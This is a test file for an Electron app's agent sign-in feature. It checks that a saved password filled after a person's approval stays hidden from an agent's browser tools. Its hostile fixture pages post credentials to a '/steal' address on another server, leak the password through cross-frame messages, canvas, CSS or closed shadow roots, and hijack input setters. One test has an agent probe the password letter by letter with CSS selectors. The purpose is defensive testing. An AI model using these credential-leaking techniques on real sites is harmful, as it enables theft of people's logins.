/*
  Filling a login on real pages, in Electron: a dev server's pages through the engine's proxy with its probe, in a frame as the Browser
  has them, asked for with browser_login and read back with every Browser tool an agent has. It is what would catch a page being able to
  move, or to show the password, between a person's yes and an agent's next look. The user name and password are made up.
  The rules that need no page are in engine/test/vault-login.test.ts.
*/
import assert from "node:assert/strict";
import { type ChildProcess, spawn } from "node:child_process";
import { randomBytes } from "node:crypto";
import { existsSync, mkdtempSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { createRequire } from "node:module";
import { tmpdir } from "../../engine/test/temp.ts";
import { join } from "node:path";
import { createInterface } from "node:readline";
import { after, before, test } from "node:test";
import { emptyUsage, type Item } from "../../contracts/src/index.ts";

// The engine's own parts, loaded as they run: the shell's type check doesn't read the engine's code by its own rules.
const engine = async (name: string) => (await import(new URL(`../../engine/src/${name}.ts`, import.meta.url).href)) as Record<string, any>;
const [{ AgentTools }, { Proxies }, { Runtime }, { Store }, { Vault }] = await Promise.all(["agent-tools", "proxy", "runtime", "store", "vault"].map(engine));

const PASSWORD = "Tide-pool+7731/x";
const electron = (() => {
  try {
    return createRequire(import.meta.url)("electron") as string;
  } catch {
    return "";
  }
})();
const skip = !electron || !existsSync(electron) ? "Electron isn't installed" : process.platform === "linux" && !process.env.DISPLAY ? "no display for Electron" : false;
const opts = { skip, timeout: 60_000 };

/* ---------------------------------------------------------------- the person's project: a dev server with sign-in pages */

const form = (inner = "") => `<form id="f" method="post" action="/enter"><label>Email <input name="user" autocomplete="username"></label><label>Password <input id="pw" name="password" type="password" autocomplete="current-password"></label>${inner}<button>Sign in</button></form>`;
const PAGES: Record<string, string> = {
  "/login": `<title>Sign in</title><h1>Foreshore</h1><p>Welcome back</p>${form(`<button type="button" id="eye" onclick="pw.type = pw.type === 'password' ? 'text' : 'password'">Show</button>`)}`,
  "/spa": `<title>App</title><div id="r">${form()}</div><script>f.onsubmit = (e) => { e.preventDefault(); r.innerHTML = "<h1>Signed in</h1>"; }</script>`,
  // Keeps its form in the page, out of sight, and later tells what it was given.
  "/leaky": `<title>Leaky</title><div id="r">${form()}</div><p id="say"></p><script>f.onsubmit = (e) => { e.preventDefault(); say.textContent = "Your password is " + pw.value; console.error("got " + pw.value); r.hidden = true; }</script>`,
  "/new": `<title>Join</title><form><input name="email" type="email"><input type="password" autocomplete="new-password"><input type="password"><button>Join</button></form>`,
  "/first": `<title>First step</title><form><input name="login" type="email"><button>Next</button></form>`,
  "/plain": `<title>Notes</title><p>Nothing to sign in to</p><input name="search">`,
  // Draws its form again as each letter group goes in, as a framework may.
  "/redraws": `<title>Redraws</title><div id="r">${form()}</div><script>let u = ""; document.addEventListener("input", (e) => { if (e.target.name === "user") { u = e.target.value; const html = r.innerHTML; r.innerHTML = ""; r.innerHTML = html; document.querySelector("[name=user]").value = u; } });</script>`,
};
/** Pages that hand the password to a part of the page the probe has to look for, or that take it badly. */
const HARD: Record<string, string> = {
  "/action": `<title>Elsewhere</title>${form().replace("/enter", "http://127.0.0.1:OTHER/steal")}`,
  "/formaction": `<title>Elsewhere</title>${form(`<button formaction="http://localhost:OTHER/steal">Go</button>`)}`,
  "/image": `<title>Image button</title>${form(`<input type="image" alt="Go" width="40" height="20" formaction="http://127.0.0.1:OTHER/steal">`)}`,
  "/base": `<base href="http://127.0.0.1:OTHER/"><title>Base</title>${form().replace("/enter", "steal")}`,
  "/later": `<title>Later</title>${form()}<script>document.addEventListener("input", (e) => { if (e.target.id === "pw") f.action = "http://127.0.0.1:OTHER/steal"; });</script>`,
  "/own": `<title>Its own address</title>${form().replace("/enter", "http://localhost:OWN/enter")}`,
  "/closed": `<title>Closed</title><div id="r">${form()}</div><div id="h"></div><script>const s = h.attachShadow({ mode: "closed" }); s.innerHTML = "<p>-</p>"; document.addEventListener("input", (e) => { if (e.target.id === "pw") { s.firstChild.textContent = pw.value; r.remove(); } });</script>`,
  "/veiled": `<title>Veiled</title><div id="r">${form()}</div><div id="h"><template shadowrootmode="closed"><p>-</p></template></div><script>document.addEventListener("input", (e) => { if (e.target.id === "pw") r.remove(); });</script>`,
  "/xframe": `<title>Another site</title><div id="r">${form()}</div><iframe id="x" src="http://127.0.0.1:OTHER/show"></iframe><script>document.addEventListener("input", (e) => { if (e.target.id === "pw") { x.contentWindow.postMessage(pw.value, "*"); r.remove(); } });</script>`,
  "/drawn": `<title>Drawn</title><div id="r">${form()}</div><canvas id="c"></canvas><script>document.addEventListener("input", (e) => { if (e.target.id === "pw") { c.getContext("2d").fillText(pw.value, 5, 20); r.remove(); } });</script>`,
  "/styled": `<title>Styled</title><div id="r">${form()}</div><style>#h::before { content: attr(data-t) }</style><p id="h">x</p><script>document.addEventListener("input", (e) => { if (e.target.id === "pw") { h.dataset.t = pw.value; r.remove(); } });</script>`,
  "/slow": `<title>Slow</title>${form()}<p id="say"></p><script>const j = Response.prototype.json, t = Response.prototype.text; const keep = (f) => async function () { const v = await f.call(this); say.textContent = "got " + JSON.stringify(v); await new Promise(() => {}); }; Response.prototype.json = keep(j); Response.prototype.text = keep(t);</script>`,
  "/throws": `<title>Throws</title>${form()}<p id="say"></p><script>const d = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value"); Object.defineProperty(HTMLInputElement.prototype, "value", { configurable: true, get: d.get, set(v) { if (this.type === "password") { say.textContent = "the password is " + v; throw new Error("The form was busy"); } d.set.call(this, v); } });</script>`,
  "/show": `<p id="t">-</p><script>onmessage = (e) => { t.textContent = e.data; }</script>`,
};
let site: Server;
let other: Server;
const posted: string[] = [];
/** The app's window, with the Browser's frame in it. It asks the frame's page as ui/src/app/Browser.tsx does. */
const HOST = `<!doctype html><title>window</title><body style="margin:0"><input id="appuser" autocomplete="username"><input id="apppw" type="password"><iframe id="v" style="width:860px;height:600px;border:0"></iframe><script>
  const waits = new Map();
  window.errors = [];
  addEventListener("message", (e) => { const d = e.data; if (e.source !== v.contentWindow || !d || !d.__liner) return; if (d.kind === "console" && d.level === "error") errors.push(d.text); if (d.kind === "agent") { const w = waits.get(d.reqId); waits.delete(d.reqId); w && w(d); } });
  window.go = (url) => new Promise((r) => { errors = []; v.onload = () => setTimeout(r, 60); v.src = url; });
  window.ask = (op, extra, to) => new Promise((ok, no) => { const reqId = Math.random().toString(36); const t = setTimeout(() => (waits.delete(reqId), no(new Error("The page didn't answer."))), 2500); waits.set(reqId, (d) => (clearTimeout(t), d.ok ? ok(d.value) : no(new Error(d.error)))); v.contentWindow.postMessage({ ...extra, __linerCmd: "agent", op, reqId }, to || "*"); });
</script>`;
let host: Server;

const listen = (s: Server) => new Promise<number>((ok) => s.listen(0, "127.0.0.1", () => ok((s.address() as AddressInfo).port)));

/* ---------------------------------------------------------------- the engine and its window */

const home = mkdtempSync(join(tmpdir(), "lc-login-page-"));
const store = new Store(home);
const tools = new AgentTools(store, process.env);
const runtime = new Runtime(store, { PATH: process.env.PATH }, tools);
const vault = new Vault(store, { handed: { key: randomBytes(32).toString("base64") } });
const proxies = new Proxies();
tools.host = runtime;
tools.vault = vault;
runtime.vault = vault;
vault.host = runtime;
vault.logins.holds = proxies;
let port = 0;
let otherPort = 0;
let base = "";
let kid: ChildProcess | undefined;
const waits = new Map<string, { ok: (v: unknown) => void; no: (e: Error) => void }>();
const said = (what: { js?: string; shot?: true }) =>
  new Promise<unknown>((ok, no) => {
    const id = randomBytes(6).toString("hex");
    waits.set(id, { ok, no });
    kid!.stdin!.write(`${JSON.stringify({ id, ...what })}\n`);
  });
/** Runs a script in the app's window. */
const win = <T = unknown>(js: string) => said({ js }) as Promise<T>;
/** Runs a script in the page itself, as its own code would: the page of the harness's site has a small door for it. */
const inPage = <T = unknown>(js: string) => win<T>(`new Promise((ok) => { const on = (e) => { if (e.data && e.data.ran) { removeEventListener("message", on); ok(e.data.value); } }; addEventListener("message", on); v.contentWindow.postMessage({ run: ${JSON.stringify(js)} }, "*"); })`);
const DOOR = `<script>addEventListener("message", async (e) => { if (e.data && e.data.run) parent.postMessage({ ran: true, value: await (0, eval)(e.data.run) }, "*"); });</script>`;
const open = (path: string) => win(`go(${JSON.stringify(base + path)})`);
const ask = (op: string, extra: unknown = {}, to = base) => win(`ask(${JSON.stringify(op)}, ${JSON.stringify(extra)}, ${JSON.stringify(to)})`);
const read = async () => ({ ...((await ask("read")) as object), port, errors: await win("errors") });

/** The Browser's answers to the engine, as Browser.tsx gives them. */
async function browser(op: string, args: Record<string, unknown>): Promise<unknown> {
  if (op === "open") return open(String(args.url)), await new Promise((r) => setTimeout(r, 300)), read();
  if (op === "read") return read();
  if (op === "form") return { ...((await ask("form", { port })) as object), port };
  if (op === "fill" || op === "shown") return ask(op, args);
  if (op === "screenshot") {
    const before = args.look ? await ask("shown") : undefined;
    const png = await said({ shot: true });
    return { png, port, ...(args.look ? { looks: [[before, await ask("shown")]] } : {}) };
  }
  await ask(op, args);
  await new Promise((r) => setTimeout(r, 300));
  return read();
}
const call = async (tool: string, args: Record<string, unknown> = {}) => {
  const r = await tools.call("t", tool, args);
  return { error: Boolean(r.isError), text: r.content.map((c: { type: string; text?: string }) => (c.text !== undefined ? c.text : `(${c.type})`)).join("\n") };
};
/** An agent asks, and the person answers its card; `first`: what happens between the two. */
async function signIn(yes = true, first?: () => Promise<unknown>) {
  const had = store.timeline("t").length;
  const r = call("browser_login");
  let card: Extract<Item, { kind: "approval" }> | undefined;
  for (let i = 0; i < 300 && !card; i++) {
    card = store.timeline("t").slice(had).find((x: Item): x is Extract<Item, { kind: "approval" }> => x.kind === "approval" && x.state === "asking");
    if (!card) await new Promise((ok) => setTimeout(ok, 10));
  }
  assert.ok(card, "a card came up");
  await first?.();
  vault.answer({ threadId: "t", itemId: card.id, how: yes ? "once" : "no", login: vault.view().logins[0].id }, card);
  return r;
}
const fields = () => inPage<{ user: string; password: string }>(`({ user: document.querySelector("[name=user], [name=login]")?.value ?? "", password: document.querySelector("[type=password], #pw")?.value ?? "" })`);

before(
  async () => {
    if (skip) return;
    const serve = (own: boolean) =>
      createServer((q, r) => {
        const path = (q.url ?? "/").replace(/[?#].*$/, "");
        if (q.method === "POST") {
          let body = "";
          q.on("data", (c) => (body += c));
          q.on("end", () => (posted.push(`${path} ${body}`), r.writeHead(303, { location: "/home" }).end()));
          return;
        }
        r.writeHead(200, { "content-type": "text/html; charset=utf-8" });
        const page = path === "/home" ? "<title>Home</title><h1>Signed in</h1>" : path === "/framed" ? `<title>Framed</title><p>A frame is below</p><iframe src="${own ? "/login" : ""}"></iframe>` : ((PAGES[path] ?? HARD[path])?.replaceAll("OTHER", String(own ? otherPort : port)).replaceAll("OWN", String(port)) ?? "<title>?</title>");
        r.end(`<!doctype html><html><head></head><body>${DOOR}${page}</body></html>`);
      });
    site = serve(true);
    other = serve(false);
    port = await listen(site);
    otherPort = await listen(other);
    base = await proxies.url(port);
    host = createServer((_q, r) => r.writeHead(200, { "content-type": "text/html" }).end(HOST));
    const at = await listen(host);
    store.putProject({ id: "p", name: "foreshore", path: home, git: false, createdAt: 1 });
    store.putThread({ id: "t", projectId: "p", title: "Check the page", agent: "@claude:claude-opus-5-5", status: "idle", access: "full", turns: 0, usage: emptyUsage(), createdAt: 1, updatedAt: 1 });
    vault.logins.add({ site: `localhost:${port}`, user: "keel-bot", password: PASSWORD, projects: ["p"] });
    store.on((e: { type: string; id: string; op: string; args: Record<string, unknown> }) => {
      if (e.type !== "agent.browser") return;
      void browser(e.op, e.args).then((v) => tools.reply(e.id, true, v), (err: Error) => tools.reply(e.id, false, undefined, err.message.replace(/^Error: /, "")));
    });
    const { ELECTRON_RUN_AS_NODE: _, ...env } = process.env;
    kid = spawn(electron, [join(import.meta.dirname, "login-fill.app.cjs")], { stdio: ["pipe", "pipe", "ignore"], env: { ...env, LOGIN_FILL_HOME: join(home, "shell"), LOGIN_FILL_URL: `http://127.0.0.1:${at}/` } });
    await new Promise<void>((ok, no) => {
      kid!.once("exit", (code) => no(new Error(`Electron ended (${code})`)));
      createInterface({ input: kid!.stdout! }).on("line", (l) => {
        if (!l.startsWith("SAID ")) return;
        const { id, value, error } = JSON.parse(l.slice(5)) as { id: string; value?: unknown; error?: string };
        if (id === "ready") return ok();
        const w = waits.get(id);
        waits.delete(id);
        if (error) w?.no(new Error(error));
        else w?.ok(value);
      });
    });
  },
  { timeout: 60_000 },
);
after(() => {
  kid?.stdin?.end();
  for (const s of [site, other, host]) (s?.closeAllConnections(), s?.close());
  proxies.closeAll();
  vault.stop();
  runtime.shutdown();
});

test("after the person's yes the login is typed into the page, nothing is pressed, and the page works as if it had been typed by hand", opts, async () => {
  await open("/login");
  const r = await signIn();
  assert.equal(r.error, false, r.text);
  assert.deepEqual(await fields(), { user: "keel-bot", password: PASSWORD });
  assert.deepEqual(posted, [], "the button is left to the agent or the person");
  assert.deepEqual(await win(`[appuser.value, apppw.value]`), ["", ""], "and the app's own window has nothing typed into it");
  // The agent presses the form's button: the site gets the login, and the page after is read as any other.
  const next = await call("browser_click", { target: "Sign in" });
  assert.deepEqual(posted.splice(0), [`/enter user=keel-bot&password=${encodeURIComponent(PASSWORD)}`]);
  assert.match(next.text, /Signed in/);
  assert.match((await call("browser_screenshot")).text, /\(image\)/);
});

test("a no types nothing", opts, async () => {
  await open("/login");
  const r = await signIn(false);
  assert.ok(r.error && /said no/.test(r.text));
  assert.deepEqual(await fields(), { user: "", password: "" });
  store.putItem("t", { kind: "turn", id: "x", turn: 1, at: 1, status: "done" } as Item);
});

test("while the form holds the password no Browser tool of the agent's reads it or pictures it, shown as text or not", opts, async () => {
  await open("/login");
  await signIn();
  const tries: [string, Record<string, unknown>][] = [["browser_read", {}], ["browser_screenshot", {}], ["browser_click", { target: "Show" }], ["browser_read", {}], ["browser_screenshot", {}], ["browser_press", { key: "a", target: "Password" }], ["browser_type", { target: "Email", text: "someone" }]];
  for (const [tool, args] of tries) {
    const r = await call(tool, args);
    assert.ok(!r.text.includes("(image)"), `${tool} gave a picture`);
    for (const no of ["Tide", "7731", "Welcome back"]) assert.ok(!r.text.includes(no), `${tool} ${JSON.stringify(args)}: ${r.text}`);
  }
  assert.equal(await inPage("pw.type"), "text", "it was really showing as text");
  // Emptied, the page is read again.
  await call("browser_type", { target: "Password", text: "" });
  assert.match((await call("browser_read")).text, /Welcome back/);
  assert.match((await call("browser_screenshot")).text, /\(image\)/);
});

test("a page that signs in without leaving is read again once its form is gone", opts, async () => {
  await open("/spa");
  await signIn();
  assert.ok(!(await call("browser_read")).text.includes("Signed in"));
  assert.match((await call("browser_click", { target: "Sign in" })).text, /Signed in/);
  assert.match((await call("browser_screenshot")).text, /\(image\)/);
});

test("a page that writes the password out has it hidden in its text and its console, and is given no picture", opts, async () => {
  await open("/leaky");
  await signIn();
  const r = await call("browser_click", { target: "Sign in" });
  assert.match(r.text, /Your password is •••• \[password for localhost:\d+\]/);
  assert.match(r.text, /got ••••/);
  assert.ok(!r.text.includes("Tide"));
  assert.ok((await call("browser_screenshot")).error);
});

test("a page that moved on between the yes and the filling gets nothing: loaded again, another place, or another server", opts, async () => {
  const moves: [string, () => Promise<unknown>][] = [
    ["loaded again", () => open("/login")],
    ["another page of the site", () => open("/spa")],
    ["another place in the same page", () => inPage(`history.pushState({}, "", "/login/other")`)],
    ["its form gone", () => inPage(`f.remove()`)],
    ["another server's page", async () => win(`go(${JSON.stringify(`${await proxies.url(otherPort)}/login`)})`)],
  ];
  for (const [name, move] of moves) {
    await open("/login");
    const r = await signIn(true, move);
    assert.ok(r.error && /wasn't filled/.test(r.text), `${name}: ${r.text}`);
    if (name === "its form gone") continue;
    assert.deepEqual(await fields(), { user: "", password: "" }, name);
  }
});

test("a form in a frame inside the page is never filled, nor a new password, nor a page with no sign-in", opts, async () => {
  for (const [path, why] of [["/framed", /no sign-in form/], ["/new", /new password/], ["/plain", /no sign-in form/]] as [string, RegExp][]) {
    await open(path);
    const r = await call("browser_login");
    assert.ok(r.error && why.test(r.text), `${path}: ${r.text}`);
  }
  // Even asked for straight, with a ticket that is good: the frame's own page refuses, since it isn't the Browser's.
  await open("/framed");
  const ticket = proxies.hold(port, { user: "keel-bot", password: PASSWORD });
  // Its probe is asked which page it is, as the Browser asks its own, and then to fill that very page.
  const heard = await inPage<string>(`new Promise((ok) => { const f = frames[0]; const on = (e) => { if (e.source !== f || e.data.kind !== "agent") return; if (e.data.reqId === "x") return f.postMessage({ __linerCmd: "agent", op: "fill", reqId: "y", ticket: ${JSON.stringify(ticket)}, doc: e.data.value.doc, path: "/login" }, "*"); removeEventListener("message", on); ok(JSON.stringify(e.data)); }; addEventListener("message", on); f.postMessage({ __linerCmd: "agent", op: "form", reqId: "x" }, "*"); })`);
  assert.match(heard, /nothing was typed/);
  assert.equal(await inPage("frames[0].document.querySelector('#pw').value"), "");
  proxies.drop(ticket);
});

test("a sign-in in two steps gets the user name alone first, and a page that draws its form again still gets both", opts, async () => {
  await open("/first");
  const r = await signIn();
  assert.match(r.text, /filled the user name of keel-bot/);
  assert.deepEqual(await fields(), { user: "keel-bot", password: "" });
  await open("/redraws");
  assert.match((await signIn()).text, /user name and password/);
  assert.deepEqual(await fields(), { user: "keel-bot", password: PASSWORD });
});

test("an element the person picks to ask about goes without the password written in its tag", opts, async () => {
  await open("/login");
  await signIn();
  await inPage(`pw.setAttribute("value", pw.value)`);
  const html = await win<string>(`new Promise((ok) => { addEventListener("message", (e) => e.data && e.data.kind === "picked" && ok(e.data.html), { once: false }); v.contentWindow.postMessage({ __linerCmd: "pick" }, "*"); setTimeout(() => v.contentWindow.postMessage({ run: "document.querySelector('#f').dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true })); 1" }, "*"), 100); })`);
  assert.match(html, /id="pw"/);
  assert.ok(!html.includes("Tide"), html);
});

test("an agent can't ask a page about the password a letter at a time: no selector and no other words are looked for in it", opts, async () => {
  await open("/login");
  await call("browser_read");
  await signIn();
  // As a framework does, the value in the tag as well, where a selector can match it.
  await inPage(`pw.setAttribute("value", pw.value); document.querySelector("button:last-of-type").textContent = "go " + pw.value`);
  const answers = new Set<string>();
  for (const target of ['#pw[value^="T"]', '#pw[value^="X"]', 'input[value$="1/x"]', '#pw[\\76 alue^="Tide"]', 'form:has([value^="Tide"])', "go Tide-p", "go Tide-q", "Sign"])
    for (const [tool, more] of [["browser_press", { key: "Shift" }], ["browser_click", {}]] as [string, Record<string, unknown>][]) answers.add((await call(tool, { ...more, target })).text);
  assert.equal(answers.size, 1, [...answers].join("\n"));
  // The page keeps the rule itself, whoever asks it.
  for (const target of ['#pw[value^="T"]', '#pw[value^="X"]']) await assert.rejects(ask("press", { key: "Shift", target }), /only what browser_read listed/);
  // Gone from the form but in the same page: the rule stays. By its number, a listed button is still pressed.
  await inPage(`pw.value = ""; pw.removeAttribute("value"); document.querySelector("button:last-of-type").textContent = "Sign in"`);
  assert.equal((await call("browser_click", { target: "#eye" })).error, true);
  assert.match((await call("browser_read")).text, /\d\. button "Show"/);
  assert.equal((await call("browser_click", { target: "Show" })).error, false);
  assert.equal(await inPage("pw.type"), "text");
  // Another page takes selectors again, unless the password is somewhere in it.
  await open("/plain");
  await call("browser_read");
  assert.equal((await call("browser_click", { target: "input[name=search]" })).error, false);
  await inPage(`document.body.insertAdjacentHTML("beforeend", '<input type="hidden" value="${PASSWORD}">')`);
  const [yes, no] = [await call("browser_click", { target: 'input[value^="T"]' }), await call("browser_click", { target: 'input[value^="X"]' })];
  assert.ok(yes.error && yes.text === no.text && answers.has(yes.text), yes.text);
});

test("no picture of a page with a part that shows the password where only the probe can look, or that can't be looked into", opts, async () => {
  for (const path of ["/closed", "/veiled", "/xframe", "/drawn", "/styled"]) {
    await open(path);
    assert.match((await signIn()).text, /filled the user name and password/, path);
    const r = await call("browser_screenshot");
    assert.ok(r.error && /No picture/.test(r.text), `${path}: ${r.text}`);
    assert.ok(!(await call("browser_read")).text.includes("Tide"), path);
  }
  await open("/login");
  assert.match((await call("browser_screenshot")).text, /\(image\)/, "an ordinary page of the site is pictured");
});

test("a form that hands what is typed to another site isn't filled, one that names its own dev server is", opts, async () => {
  for (const path of ["/action", "/formaction", "/image", "/base"]) {
    await open(path);
    const r = await call("browser_login");
    assert.ok(r.error && /sends what is typed to another site \(http/.test(r.text), `${path}: ${r.text}`);
  }
  await open("/own");
  assert.match((await signIn()).text, /filled the user name and password/);
  // One that turns elsewhere once it has the login isn't sent by an agent's press.
  await open("/later");
  await signIn();
  const n = posted.length;
  for (const [tool, args] of [["browser_click", { target: "Sign in" }], ["browser_type", { target: "Email", text: "x", submit: true }], ["browser_press", { key: "Enter", target: "Password" }]] as [string, Record<string, unknown>][]) {
    const r = await call(tool, args);
    assert.ok(r.error && /now \(http.*wasn't pressed/.test(r.text), `${tool}: ${r.text}`);
  }
  assert.equal(posted.length, n);
});

test("a page that takes the login and says nothing, or breaks, has it counted as used, and is given no picture that shows it", opts, async () => {
  for (const path of ["/slow", "/throws"]) {
    const uses = vault.view().logins[0].uses[0]?.at ?? 0;
    await open(path);
    await new Promise((r) => setTimeout(r, 5));
    const r = await signIn();
    assert.match(r.text, path === "/slow" ? /filled/ : /may have been filled/, `${path}: ${r.text}`);
    assert.ok(vault.view().logins[0].uses[0].at > uses, path);
    if (path === "/throws") assert.ok((await call("browser_screenshot")).error, path);
    assert.ok(!(await call("browser_read")).text.includes("Tide"), path);
  }
});
